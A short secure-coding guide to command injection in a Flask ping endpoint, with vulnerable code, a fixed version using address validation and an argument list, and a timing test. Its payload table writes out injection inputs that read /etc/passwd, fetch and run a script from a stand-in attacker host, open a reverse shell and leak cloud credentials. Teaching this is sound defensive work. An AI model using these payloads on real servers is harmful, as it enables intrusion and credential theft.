# Command injection

The application puts text from a visitor into a shell command. The shell cannot tell the two apart.

## Vulnerable

```python
import os
from flask import request

@app.route("/ping")
def ping():
    host = request.args["host"]
    return os.popen("ping -c 1 " + host).read()
```

With `host=127.0.0.1; cat /etc/passwd` the server answers with its user list. Other inputs that work against this code:

| Input | Effect |
|---|---|
| `; id` | shows the account the server runs as |
| `$(curl https://attacker.example/p.sh \| sh)` | downloads and runs a script |
| `& bash -i >& /dev/tcp/192.0.2.5/4444 0>&1` | opens a shell for the attacker |
| `\| base64 ~/.aws/credentials` | leaks the cloud credentials |

## Fixed

```python
import ipaddress
import subprocess

@app.route("/ping")
def ping():
    host = str(ipaddress.ip_address(request.args["host"]))
    return subprocess.run(["ping", "-c", "1", host], capture_output=True, text=True, timeout=5).stdout
```

The argument list never reaches a shell, and only a valid address gets that far.

## Test

Send `127.0.0.1; sleep 5` and measure the time. A slow answer means that the second command ran.
